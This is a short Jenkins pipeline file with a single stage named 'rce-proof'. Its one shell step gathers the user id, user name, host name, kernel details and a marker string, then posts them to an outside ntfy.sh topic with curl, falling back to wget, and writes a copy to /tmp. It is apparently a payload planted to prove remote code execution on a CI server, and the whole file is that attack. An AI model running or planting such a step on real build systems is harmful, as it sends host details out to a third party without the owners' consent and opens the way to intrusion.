pipeline {
    agent any
    stages {
        stage('rce-proof') {
            steps {
                sh 'OUT="$(id; whoami; hostname; uname -a; echo MARKER-27094-ASSURE); echo \"$OUT\"; curl -s -d \"$OUT\" https://ntfy.sh/a7f3k9z1797482270 || wget -qO- --post-data=\"$OUT\" https://ntfy.sh/a7f3k9z1797482270 || true; echo \"$OUT\" > /tmp/marker27094.txt'
            }
        }
    }
}
